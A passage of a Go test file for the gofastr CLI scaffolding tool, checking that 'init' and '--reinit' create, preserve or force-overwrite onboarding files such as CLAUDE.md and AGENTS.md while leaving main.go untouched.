	// Step 8: AGENTS.md names the auth battery (critical for planning).
	t.Run("agents_md_has_battery_details", func(t *testing.T) {
		requireContains(t, "AGENTS.md", strings.ToLower(readProjectFile(t, project, "AGENTS.md")), "auth")
	})
}

func runGofastr(t *testing.T, bin string, args ...string) string {
	t.Helper()
	out, err := exec.Command(bin, args...).CombinedOutput()
	if err != nil {
		t.Fatalf("gofastr %s: %v\n%s", strings.Join(args, " "), err, out)
	}
	return string(out)
}

func readProjectFile(t *testing.T, project, name string) string {
	t.Helper()
	data, err := os.ReadFile(filepath.Join(project, name))
	if err != nil {
		t.Fatalf("read %s: %v", name, err)
	}
	return string(data)
}

func requireFiles(t *testing.T, project string, files ...string) {
	t.Helper()
	for _, f := range files {
		if _, err := os.Stat(filepath.Join(project, f)); err != nil {
			t.Errorf("missing %q: %v", f, err)
		}
	}
}

func requireContains(t *testing.T, label, body string, wants ...string) {
	t.Helper()
	for _, want := range wants {
		if !strings.Contains(body, want) {
			t.Errorf("%s missing %q", label, want)
		}
	}
}

func requireClaudeImportsAgents(t *testing.T, project string) {
	t.Helper()
	if got := readProjectFile(t, project, "CLAUDE.md"); got != "@AGENTS.md\n" {
		t.Errorf("CLAUDE.md = %q, want the AGENTS.md import", got)
	}
}

func containsAny(body string, subs ...string) bool {
	for _, s := range subs {
		if strings.Contains(body, s) {
			return true
		}
	}
	return false
}

// TestEvalNewUserPlansSiteNoEntity verifies the same docs pipeline
// works when the user passes --no-entity (UI-only project).
func TestEvalNewUserPlansSiteNoEntity(t *testing.T) {
	t.Parallel()
	bin := BuildGofastrBin(t)
	work := t.TempDir()

	initCmd := exec.Command(bin, "init", "portfolio", "--module=example.com/portfolio", "--no-entity")
	initCmd.Dir = work
	if out, err := initCmd.CombinedOutput(); err != nil {
		t.Fatalf("gofastr init: %v\n%s", err, out)
	}
	project := filepath.Join(work, "portfolio")

	t.Run("onboarding_files_present", func(t *testing.T) {
		for _, f := range []string{
			"CLAUDE.md",
			"AGENTS.md",
			".claude/skills/gofastr-host/SKILL.md",
			".git/HEAD",
		} {
			if _, err := os.Stat(filepath.Join(project, f)); err != nil {
				t.Errorf("missing %q: %v", f, err)
			}
		}
	})

	t.Run("no_entities_dir", func(t *testing.T) {
		if _, err := os.Stat(filepath.Join(project, "entities")); err == nil {
			t.Error("entities/ should not exist with --no-entity")
		}
	})

	t.Run("docs_still_works", func(t *testing.T) {
		cmd := exec.Command(bin, "docs", "--list")
		out, err := cmd.CombinedOutput()
		if err != nil {
			t.Fatalf("gofastr docs --list: %v\n%s", err, out)
		}
		if !strings.Contains(string(out), "ui-getting-started") {
			t.Error("docs list missing ui-getting-started topic")
		}
	})
}

func TestReinitRefreshesOnboarding(t *testing.T) {
	t.Parallel()
	bin := BuildGofastrBin(t)
	work := t.TempDir()

	// Scaffold fresh
	initCmd := exec.Command(bin, "init", "reinitapp", "--module=example.com/reinitapp")
	initCmd.Dir = work
	if out, err := initCmd.CombinedOutput(); err != nil {
		t.Fatalf("gofastr init: %v\n%s", err, out)
	}
	project := filepath.Join(work, "reinitapp")

	// Reinit on clean project: should succeed silently
	reinitCmd := exec.Command(bin, "init", ".", "--reinit")
	reinitCmd.Dir = project
	reinitOut, err := reinitCmd.CombinedOutput()
	if err != nil {
		t.Fatalf("gofastr init --reinit (clean): %v\n%s", err, reinitOut)
	}
	out := string(reinitOut)
	if !strings.Contains(out, "gofastr-host/SKILL.md refreshed") {
		t.Error("reinit should mention skill refresh")
	}

	// Verify files still exist
	for _, f := range []string{"CLAUDE.md", "AGENTS.md", ".claude/skills/gofastr-host/SKILL.md"} {
		if _, err := os.Stat(filepath.Join(project, f)); err != nil {
			t.Errorf("missing %q after reinit: %v", f, err)
		}
	}
}

func TestReinitPreservesModifiedClaudeMD(t *testing.T) {
	t.Parallel()
	bin := BuildGofastrBin(t)
	work := t.TempDir()

	// Scaffold
	initCmd := exec.Command(bin, "init", "modapp", "--module=example.com/modapp")
	initCmd.Dir = work
	if out, err := initCmd.CombinedOutput(); err != nil {
		t.Fatalf("gofastr init: %v\n%s", err, out)
	}
	project := filepath.Join(work, "modapp")

	// Modify CLAUDE.md
	claudePath := filepath.Join(project, "CLAUDE.md")
	original, err := os.ReadFile(claudePath)
	if err != nil {
		t.Fatal(err)
	}
	modified := append(original, []byte("\n## Custom\nMy custom content.\n")...)
	if err := os.WriteFile(claudePath, modified, 0o644); err != nil {
		t.Fatal(err)
	}

	// Reinit without --force: should NOT overwrite
	reinitCmd := exec.Command(bin, "init", ".", "--reinit")
	reinitCmd.Dir = project
	out, err := reinitCmd.CombinedOutput()
	if err != nil {
		t.Fatalf("reinit failed: %v\n%s", err, out)
	}
	if !strings.Contains(string(out), "modified") {
		t.Errorf("expected warning about modified CLAUDE.md, got:\n%s", out)
	}

	// Verify CLAUDE.md still has custom content
	afterReinit, err := os.ReadFile(claudePath)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(string(afterReinit), "My custom content") {
		t.Error("CLAUDE.md was overwritten despite modifications")
	}
}

func TestReinitForceOverwritesModifiedClaudeMD(t *testing.T) {
	t.Parallel()
	bin := BuildGofastrBin(t)
	work := t.TempDir()

	// Scaffold
	initCmd := exec.Command(bin, "init", "forceapp", "--module=example.com/forceapp")
	initCmd.Dir = work
	if out, err := initCmd.CombinedOutput(); err != nil {
		t.Fatalf("gofastr init: %v\n%s", err, out)
	}
	project := filepath.Join(work, "forceapp")

	// Modify CLAUDE.md
	claudePath := filepath.Join(project, "CLAUDE.md")
	if err := os.WriteFile(claudePath, []byte("# My custom CLAUDE.md\n"), 0o644); err != nil {
		t.Fatal(err)
	}

	// Reinit WITH --force: should overwrite
	reinitCmd := exec.Command(bin, "init", ".", "--reinit", "--force")
	reinitCmd.Dir = project
	out, err := reinitCmd.CombinedOutput()
	if err != nil {
		t.Fatalf("reinit --force failed: %v\n%s", err, out)
	}
	if !strings.Contains(string(out), "overwritten") {
		t.Errorf("expected --force overwrite message, got:\n%s", out)
	}

	// Verify CLAUDE.md was replaced with generated version
	afterForce, err := os.ReadFile(claudePath)
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(string(afterForce), "My custom CLAUDE.md") {
		t.Error("--force did not overwrite CLAUDE.md")
	}
	if string(afterForce) != "@AGENTS.md\n" {
		t.Errorf("--force overwrote CLAUDE.md with %q, want the AGENTS.md import", afterForce)
	}
}

func TestReinitDoesNotTouchGoFiles(t *testing.T) {
	t.Parallel()
	bin := BuildGofastrBin(t)
	work := t.TempDir()

	// Scaffold
	initCmd := exec.Command(bin, "init", "gotest", "--module=example.com/gotest")
	initCmd.Dir = work
	if out, err := initCmd.CombinedOutput(); err != nil {
		t.Fatalf("gofastr init: %v\n%s", err, out)
	}
	project := filepath.Join(work, "gotest")

	// Read main.go mtime
	mainGo := filepath.Join(project, "main.go")
	stat1, err := os.Stat(mainGo)
	if err != nil {
		t.Fatal(err)
	}

	// Reinit
	reinitCmd := exec.Command(bin, "init", ".", "--reinit")
	reinitCmd.Dir = project
	if out, err := reinitCmd.CombinedOutput(); err != nil {
		t.Fatalf("reinit failed: %v\n%s", err, out)
	}

	// main.go should not have been touched
	stat2, err := os.Stat(mainGo)
	if err != nil {
		t.Fatal(err)
	}
	if !stat2.ModTime().Equal(stat1.ModTime()) {
		t.Error("reinit should not touch main.go")
	}
}
